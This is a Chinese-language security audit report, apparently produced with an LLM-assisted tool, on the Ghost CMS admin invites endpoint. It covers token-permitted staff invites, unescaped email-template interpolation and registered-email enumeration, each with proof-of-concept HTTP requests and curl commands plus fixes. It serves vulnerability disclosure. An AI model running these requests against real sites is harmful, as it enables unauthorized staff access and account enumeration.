# 接口审计报告

## 1. 审计入口
- 审计函数：`api.invites.add`
- 路由/URL：`POST /ghost/api/admin/invites`
- 文件位置：[routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js#L327)
- 认证要求：`mw.authAdminApi`

## 2. 外部输入列表

| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
|---|---|---|---|---|---|
| 请求头 | `Authorization` | 管理 API 鉴权链 | `Ghost <jwt>` | 是 | integration token 允许调用 |
| Cookie | `ghost-admin-api-session` | session 鉴权 | Cookie | 是 | 后台会话 |
| Body | `invites[0].email` | JSON Body | string/email | 是 | 被邀请邮箱 |
| Body | `invites[0].role_id` | JSON Body | string | 是 | 影响邀请目标角色 |
| Header | `Origin` / `Host` | 管理域约束 | string | 是 | 参与后台来源/重定向 |

## 3. 数据流分析
1. 路由在 [routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js#L327) 注册为 `POST /ghost/api/admin/invites`。
2. `tokenPermissionCheck` 对 integration token 明确允许 `invites: ['POST']`，见 [middleware.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/middleware.js#L57)。
3. 控制器 [invites.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/invites.js#L90)：
   - 强制 `role_id` 和 `email`
   - 把 `role_id` 放入 `unsafeAttrs`
   - 调用 `invites.add(...)`
4. 额外输入校验位于 [validators/input/invites.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/utils/validators/input/invites.js#L9)，会先查 `User.findOne({email})`，若邮箱已注册则返回 `User is already registered.`。
5. `Invite.permissible()` 位于 [invite.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/models/invite.js#L57)，会根据 `role_id` 查询目标角色并限制：
   - 禁止邀请 `Owner`
   - 普通 owner/admin 用户只能邀请 `Administrator/Editor/Author/Contributor/Super Editor`
   - editor 只能邀请 `Author/Contributor`
   - API key 只能邀请 `Editor/Author/Contributor/Super Editor`
6. 服务层 [services/invites.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/invites/invites.js#L22) 的流程是：
   - 查找同邮箱旧 invite，存在则删除
   - 创建新 invite
   - 生成 token 并组装 `resetLink`
   - 根据当前 `user.name/email` 选择邮件模板
   - 调用 `mailService.utils.generateContent(...)`
   - 发送邮件
   - 将 invite 状态改为 `sent`
7. `Invite.add()` 会按 `email + expires + db_hash` 生成 token，时效一周，见 [invite.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/models/invite.js#L39)。
8. 邮件 HTML 由 [email-content-generator.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/lib/email-content-generator.js#L39) 使用 `_.template` 直接插值，模板 [invite-user.html](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/mail/templates/invite-user.html#L130) 会把 `blogName`、`invitedByName`、`invitedByEmail`、`resetLink` 原样放进 HTML 与属性上下文。

## 4. 漏洞列表

### 漏洞 1: integration token 可创建 staff 邀请，权限面偏宽
- 结论：存在
- 漏洞等级：中
- 漏洞原理：
  `tokenPermissionCheck` 允许 integration token 调用 `POST /invites`。虽然 `Invite.permissible()` 会限制可邀请角色，不允许直接邀请 Owner，但 API key 仍能邀请 `Editor/Author/Contributor/Super Editor`。这意味着一旦 integration token 泄露，攻击者可以借此为任意邮箱创建有效 staff 邀请邮件，扩展后台访问面。
- 漏洞触发数据流：
  `POST /ghost/api/admin/invites`
  -> `mw.authAdminApi`
  -> `tokenPermissionCheck(allow invites POST)`
  -> `api.invites.add`
  -> `Invite.permissible(role_id)`
  -> `services/invites.add`
  -> `Invite.add`
  -> 发送邀请邮件
- 漏洞触发 URL 参数构造：
```http
POST /ghost/api/admin/invites HTTP/1.1
Host: target
Authorization: Ghost <valid-integration-token>
Content-Type: application/json

{
  "invites": [
    {
      "email": "attacker@example.com",
      "role_id": "<editor-role-id>"
    }
  ]
}
```
- 漏洞利用脚本或命令行：
```bash
curl 'https://target/ghost/api/admin/invites' \
  -X POST \
  -H 'Authorization: Ghost <valid-integration-token>' \
  -H 'Content-Type: application/json' \
  --data '{"invites":[{"email":"attacker@example.com","role_id":"<editor-role-id>"}]}'
```
- 影响：
  泄露的 integration token 可被用于建立新的 staff 身份入口，扩大后续持久化控制面。
- 利用前提：
  需要有效 integration token。
- 现有防护：
  角色白名单、禁止邀请 Owner、staff 数量限制。
- 修复建议：
  将 `POST /invites` 从 integration token allowlist 中移除，或要求额外的人类会话确认。

### 漏洞 2: 邀请邮件模板存在 HTML/属性注入面
- 结论：可能存在
- 漏洞等级：中
- 漏洞原理：
  邀请邮件 HTML 由 `_.template` 做纯插值，不做 HTML escaping。模板中的 `{{invitedByName}}`、`{{blogName}}`、`{{invitedByEmail}}` 直接进入 HTML 文本和 `mailto:` 属性。如果管理员名称、站点标题或相关字段允许包含 HTML 特殊字符，则可能在邮件 HTML 中形成内容注入，影响收件人的邮件客户端渲染，最坏情况下可造成钓鱼样式内容污染。
- 漏洞触发数据流：
  `POST /ghost/api/admin/invites`
  -> `services/invites.add`
  -> `emailData.invitedByName / invitedByEmail / blogName`
  -> `mailService.utils.generateContent`
  -> `EmailContentGenerator.getContent`
  -> `_.template(content)`
  -> `invite-user.html` 中插入 `{{invitedByName}}` / `{{invitedByEmail}}`
  -> 邮件 HTML 输出
- 漏洞触发 URL 参数构造：
```http
POST /ghost/api/admin/invites HTTP/1.1
Host: target
Cookie: ghost-admin-api-session=<valid-session>
Content-Type: application/json

{
  "invites": [
    {
      "email": "victim@example.com",
      "role_id": "<author-role-id>"
    }
  ]
}
```
说明：真正的污染载荷通常不在本接口 body，而是预先写入当前登录用户 `name` 或站点 `title`。
- 漏洞利用脚本或命令行：
```bash
curl 'https://target/ghost/api/admin/invites' \
  -X POST \
  -H 'Cookie: ghost-admin-api-session=<valid-session>' \
  -H 'Content-Type: application/json' \
  --data '{"invites":[{"email":"victim@example.com","role_id":"<author-role-id>"}]}'
```
- 影响：
  可污染 staff 邀请邮件内容，增加钓鱼、社工或邮件客户端 UI 欺骗风险。
- 利用前提：
  攻击者需要先控制管理员名称、站点标题或相关字段之一。
- 现有防护：
  角色权限检查；已注册邮箱阻断。
- 修复建议：
  邮件模板插值应改为默认 HTML escape；属性上下文尤其要单独编码。

### 漏洞 3: 已注册邮箱枚举
- 结论：存在
- 漏洞等级：低
- 漏洞原理：
  输入校验器会先按邮箱查 `User`，若存在则直接返回固定错误 `User is already registered.`。因此有权限调用此接口的主体可以利用响应差异判断某个邮箱是否已经是后台用户。
- 漏洞触发数据流：
  `POST /ghost/api/admin/invites`
  -> `validators/input/invites.add`
  -> `models.User.findOne({email})`
  -> 若存在则返回 `ValidationError("User is already registered.")`
- 漏洞触发 URL 参数构造：
```http
POST /ghost/api/admin/invites HTTP/1.1
Host: target
Authorization: Ghost <valid-integration-token>
Content-Type: application/json

{
  "invites": [
    {
      "email": "target-admin@example.com",
      "role_id": "<author-role-id>"
    }
  ]
}
```
- 漏洞利用脚本或命令行：
```bash
curl -s 'https://target/ghost/api/admin/invites' \
  -X POST \
  -H 'Authorization: Ghost <valid-integration-token>' \
  -H 'Content-Type: application/json' \
  --data '{"invites":[{"email":"target-admin@example.com","role_id":"<author-role-id>"}]}'
```
- 影响：
  可被用来确认站点后台用户邮箱，辅助钓鱼或密码攻击。
- 利用前提：
  需要有效后台身份或 integration token。
- 现有防护：
  后台鉴权。
- 修复建议：
  返回通用响应，不泄露“已注册/未注册”差异。

## 5. 待验证点
- 需要运行态确认 integration token 默认对应的角色是否广泛存在于第三方集成。
- 需要确认管理员 `name` 和站点 `title` 的写入链是否允许危险字符原样保存。

## 6. 结论
这个接口的核心风险集中在两点：一是 integration token 被授予了创建 staff 邀请的能力，二是邀请邮件模板存在未转义内容注入面。相比读取类接口，它更接近一个高价值的权限扩张和邮件污染入口。
